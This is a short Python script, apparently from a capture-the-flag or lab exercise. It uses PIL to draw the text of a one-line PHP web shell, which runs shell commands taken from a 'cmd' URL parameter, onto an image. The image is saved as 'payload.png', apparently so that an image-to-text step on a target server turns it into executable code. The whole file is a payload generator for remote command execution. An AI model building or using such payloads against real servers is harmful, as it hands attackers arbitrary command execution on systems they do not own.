#!/usr/bin/env python3
from PIL import Image, ImageDraw, ImageFont

text = "<?php system($_GET['cmd']); ?>"

img = Image.new('RGB', (900, 200), color='white')
draw = ImageDraw.Draw(img)

font = ImageFont.truetype("/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf", 32)
draw.text((20, 70), text, fill='black', font=font)
img.save('payload.png')
